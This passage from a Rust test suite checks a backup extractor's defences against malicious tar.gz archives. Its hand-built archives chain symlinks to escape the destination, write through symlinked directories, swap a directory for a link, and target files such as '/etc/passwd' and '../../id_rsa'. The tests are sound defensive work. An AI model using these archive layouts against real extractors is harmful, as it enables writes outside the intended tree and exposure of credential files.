                    "agentcage-backup/config/skills/alias.py".into(),
                    "tool.py".into(),
                ),
                Member::Symlink(
                    "agentcage-backup/config/skills/up.py".into(),
                    "../skills/tool.py".into(),
                ),
                // Dangling, and therefore fine: nothing is followed.
                Member::Symlink(
                    "agentcage-backup/config/dangling".into(),
                    "nowhere.txt".into(),
                ),
            ],
        )
        .unwrap();

        let out = dir.join("out");
        extract_into(&path, &out).unwrap();
        let config = out.join("agentcage-backup/config");
        for link in ["skills/alias.py", "skills/up.py", "dangling"] {
            assert!(
                fs::symlink_metadata(config.join(link))
                    .unwrap()
                    .is_symlink(),
                "{link} must come back as a link"
            );
        }
        assert_eq!(
            fs::read_link(config.join("skills/alias.py")).unwrap(),
            std::path::Path::new("tool.py")
        );
        // Following it lands on the real file, which is the point.
        assert_eq!(
            fs::read_to_string(config.join("skills/alias.py")).unwrap(),
            "print('hi')\n"
        );
        assert!(!config.join("dangling").exists(), "still dangling");
    }

    /// One member of a hand-made archive, for [`plant_all`].
    enum Planted<'a> {
        Dir(&'a str),
        File(&'a str, &'a [u8]),
        Link(&'a str, &'a str),
    }

    /// Write an archive holding `members` *in the order given*.
    ///
    /// [`write_targz`] sorts, and every attack below is an ordering: a
    /// link first, then a member that walks through it.
    fn plant_all(path: &std::path::Path, members: &[Planted<'_>]) {
        let mut builder = tar::Builder::new(Vec::new());
        for member in members {
            let mut header = tar::Header::new_gnu();
            header.set_mtime(0);
            match member {
                Planted::Dir(name) => {
                    header.set_entry_type(tar::EntryType::Directory);
                    header.set_mode(0o755);
                    header.set_size(0);
                    builder
                        .append_data(&mut header, format!("{name}/"), std::io::empty())
                        .unwrap();
                }
                Planted::File(name, data) => {
                    header.set_entry_type(tar::EntryType::Regular);
                    header.set_mode(0o644);
                    header.set_size(data.len() as u64);
                    builder.append_data(&mut header, name, *data).unwrap();
                }
                Planted::Link(name, target) => {
                    header.set_entry_type(tar::EntryType::Symlink);
                    header.set_mode(0o777);
                    header.set_size(0);
                    builder.append_link(&mut header, name, target).unwrap();
                }
            }
        }
        let raw = builder.into_inner().unwrap();
        let mut gz = flate2::GzBuilder::new().mtime(0).write(
            fs::File::create(path).unwrap(),
            flate2::Compression::default(),
        );
        gz.write_all(&raw).unwrap();
        gz.finish().unwrap();
    }

    /// Links compose. `x -> .` is innocent, and `x/y -> ..` is judged
    /// two directories deep, where `..` stays inside — but it is
    /// created *through* `x`, one level up, as `y -> ..`. Each further
    /// link climbs one more, and the regular file at the end is written
    /// outside the destination. Every target here passes the lexical
    /// rule; the refusal is for walking through a link at all.
    #[test]
    fn a_chain_of_in_tree_symlinks_cannot_carry_a_write_outside() {
        let dir = TestDir::new("archive-symlink-chain");
        let path = dir.join("evil.tar.gz");
        plant_all(
            &path,
            &[
                Planted::Link("agentcage-backup/x", "."),
                Planted::Link("agentcage-backup/x/y", ".."),
                Planted::Link("agentcage-backup/y/z", ".."),
                Planted::File("agentcage-backup/y/z/escaped", b"pwned\n"),
            ],
        );
        let out = dir.join("out");
        let error = extract_into(&path, &out).unwrap_err();
        assert!(
            matches!(
                &error,
                ArchiveError::LinkTraversal { name, link }
                    if name == "agentcage-backup/x/y" && link == "agentcage-backup/x"
            ),
            "{error:?}"
        );
        assert!(!dir.join("escaped").exists(), "written outside `out`");
        assert!(
            fs::symlink_metadata(out.join("agentcage-backup/y")).is_err(),
            "the second link was created through the first"
        );
    }

    /// The plain form: a member under a directory that is a link. The
    /// link stays inside, so the write would too — and it is refused
    /// all the same, because "where does this link point" is the
    /// question the chain above shows cannot be answered from its text.
    /// Neither a file, a directory nor another link goes through.
    #[test]
    fn a_member_under_a_symlinked_directory_is_refused() {
        for (label, last) in [
            ("file", Planted::File("agentcage-backup/config/d/K", b"v")),
            ("dir", Planted::Dir("agentcage-backup/config/d/sub")),
            ("link", Planted::Link("agentcage-backup/config/d/l", "K")),
            // Landing on the link itself is the same thing for a
            // directory: `create_dir_all` would have accepted it, and
            // the `chmod` would have gone to `secrets`.
            ("dir-on-link", Planted::Dir("agentcage-backup/config/d")),
        ] {
            let dir = TestDir::new(&format!("archive-symlink-parent-{label}"));
            let path = dir.join("evil.tar.gz");
            plant_all(
                &path,
                &[
                    Planted::Dir("agentcage-backup/secrets"),
                    Planted::Dir("agentcage-backup/config"),
                    Planted::Link("agentcage-backup/config/d", "../secrets"),
                    last,
                ],
            );
            let out = dir.join("out");
            let error = extract_into(&path, &out).unwrap_err();
            assert!(
                matches!(
                    &error,
                    ArchiveError::LinkTraversal { link, .. }
                        if link == "agentcage-backup/config/d"
                ),
                "{label}: {error:?}"
            );
            assert_eq!(
                fs::read_dir(out.join("agentcage-backup/secrets"))
                    .unwrap()
                    .count(),
                0,
                "{label}: something was written through the link"
            );
        }
    }

    /// A second member of the same name must not turn a directory into
    /// a link: everything already extracted under it would be replaced
    /// by whatever the link points at, for the members that follow and
    /// for the restore that reads the tree afterwards.
    #[test]
    fn a_duplicate_member_cannot_replace_a_directory_with_a_link() {
        let dir = TestDir::new("archive-dup-dir-link");
        let path = dir.join("evil.tar.gz");
        plant_all(
            &path,
            &[
                Planted::Dir("agentcage-backup/secrets"),
                Planted::Dir("agentcage-backup/config"),
                Planted::File("agentcage-backup/config/cage.yaml", b"name: x\n"),
                Planted::Link("agentcage-backup/config", "secrets"),
                Planted::File("agentcage-backup/config/K", b"v"),
            ],
        );
        let out = dir.join("out");
        let error = extract_into(&path, &out).unwrap_err();
        assert!(
            matches!(
                &error,
                ArchiveError::ReplacesDirectory { name } if name == "agentcage-backup/config"
            ),
            "{error:?}"
        );
        assert!(
            fs::symlink_metadata(out.join("agentcage-backup/config"))
                .unwrap()
                .is_dir()
        );
        assert!(!out.join("agentcage-backup/secrets/K").exists());
    }

    /// The same trick one level down: a link, then a regular file of
    /// the same name. `File::create` follows the link and writes the
    /// file's bytes to its target.
    #[test]
    fn a_file_member_is_not_written_through_a_link_of_the_same_name() {
        let dir = TestDir::new("archive-dup-file-link");
        let path = dir.join("evil.tar.gz");
        plant_all(
            &path,
            &[
                Planted::Link("agentcage-backup/f", "g"),
                Planted::File("agentcage-backup/f", b"through\n"),
            ],
        );
        let out = dir.join("out");
        let error = extract_into(&path, &out).unwrap_err();
        assert!(
            matches!(
                &error,
                ArchiveError::LinkTraversal { name, link }
                    if name == "agentcage-backup/f" && link == "agentcage-backup/f"
            ),
            "{error:?}"
        );
        assert!(!out.join("agentcage-backup/g").exists());
    }

    /// What is still allowed for a repeated name: a later regular file
    /// or link replaces an earlier regular file or link.
    #[test]
    fn a_repeated_name_keeps_the_last_file_or_link() {
        let dir = TestDir::new("archive-dup-last-wins");
        let path = dir.join("x.tar.gz");
        plant_all(
            &path,
            &[
                Planted::File("agentcage-backup/a", b"first\n"),
                Planted::File("agentcage-backup/a", b"second\n"),
                Planted::Link("agentcage-backup/l", "nowhere"),
                Planted::Link("agentcage-backup/l", "a"),
                Planted::File("agentcage-backup/b", b"file\n"),
                Planted::Link("agentcage-backup/b", "a"),
            ],
        );
        let out = dir.join("out/agentcage-backup");
        extract_into(&path, &dir.join("out")).unwrap();
        assert_eq!(fs::read(out.join("a")).unwrap(), b"second\n");
        assert_eq!(
            fs::read_link(out.join("l")).unwrap(),
            std::path::Path::new("a")
        );
        assert_eq!(
            fs::read_link(out.join("b")).unwrap(),
            std::path::Path::new("a")
        );
        let mode = fs::metadata(out.join("a")).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600);
    }

    /// The escape that needs no write through a link at all: `a -> .`
    /// stays inside, and `b -> a/..` stays inside *as text*, but `a/..`
    /// is the parent of what `a` resolves to. Anything that later reads
    /// `b/<path>` reads outside the tree.
    #[test]
    fn a_symlink_that_climbs_after_a_name_is_refused() {
        let dir = TestDir::new("archive-symlink-through");
        let path = dir.join("evil.tar.gz");
        plant_all(
            &path,
            &[
                Planted::Link("agentcage-backup/a", "."),
                Planted::Link("agentcage-backup/b", "a/../.."),
            ],
        );
        let out = dir.join("out");
        let error = extract_into(&path, &out).unwrap_err();
        assert!(
            matches!(
                &error,
                ArchiveError::UnsafeLink { name, target }
                    if name == "agentcage-backup/b" && target == "a/../.."
            ),
            "{error:?}"
        );
        assert!(fs::symlink_metadata(out.join("agentcage-backup/b")).is_err());
    }

    /// The containment rule both halves of a backup ask, on its own.
    #[test]
    fn link_containment_is_judged_from_the_links_own_directory() {
        use super::link_stays_inside;
        use std::path::Path;

        assert!(link_stays_inside(Path::new("skills/alias.py"), "tool.py"));
        assert!(link_stays_inside(Path::new("dangling"), "nowhere.txt"));
        assert!(link_stays_inside(Path::new("a/b/link"), "../c/d"));
        assert!(link_stays_inside(Path::new("a/link"), "./x"));
        // Climbs exactly to the root, then back in.
        assert!(link_stays_inside(Path::new("a/link"), "../a/x"));

        assert!(!link_stays_inside(Path::new("host-link"), "/etc/passwd"));
        assert!(!link_stays_inside(Path::new("link"), "../x"));
        assert!(!link_stays_inside(
            Path::new("skills/escape"),
            "../../id_rsa"
        ));
        assert!(!link_stays_inside(Path::new("a/b/link"), "../../../x"));
        assert!(!link_stays_inside(Path::new("link"), ""));

        // `..` after a name is the parent of whatever the name resolves
        // to, which the text does not say.
        assert!(!link_stays_inside(Path::new("a/link"), "b/../c"));
        assert!(!link_stays_inside(Path::new("a/b/link"), "../c/../d"));
        assert!(!link_stays_inside(Path::new("link"), "a/.."));
        assert!(link_stays_inside(Path::new("a/b/link"), "./../../c/./d"));
    }

    /// A half-copied backup: the gzip stream ends inside a member. It
    /// has to be an error, not a panic and not a silent short read.
    #[test]
    fn a_truncated_archive_is_an_io_error() {
        let dir = TestDir::new("archive-truncated");
        let path = dir.join("x.tar.gz");
        write_targz(
            &path,
            &[Member::File(
                "agentcage-backup/manifest.json".into(),
                vec![b'x'; 200_000],
            )],
        )
        .unwrap();
        let whole = fs::read(&path).unwrap();
        let cut = dir.join("cut.tar.gz");
        fs::write(&cut, &whole[..whole.len() / 2]).unwrap();

        let error = read_member(&cut, "agentcage-backup/manifest.json").unwrap_err();
        assert!(matches!(error, ArchiveError::Io(_)), "{error:?}");
        let error = extract_into(&cut, &dir.join("out")).unwrap_err();
        assert!(matches!(error, ArchiveError::Io(_)), "{error:?}");
    }

    /// Not gzip at all.
    #[test]
    fn a_non_archive_is_an_io_error() {
        let dir = TestDir::new("archive-garbage");
        let path = dir.join("x.tar.gz");
        fs::write(&path, b"this is not a tarball").unwrap();
        assert!(matches!(
            read_member(&path, "anything").unwrap_err(),
            ArchiveError::Io(_)
        ));
    }
}
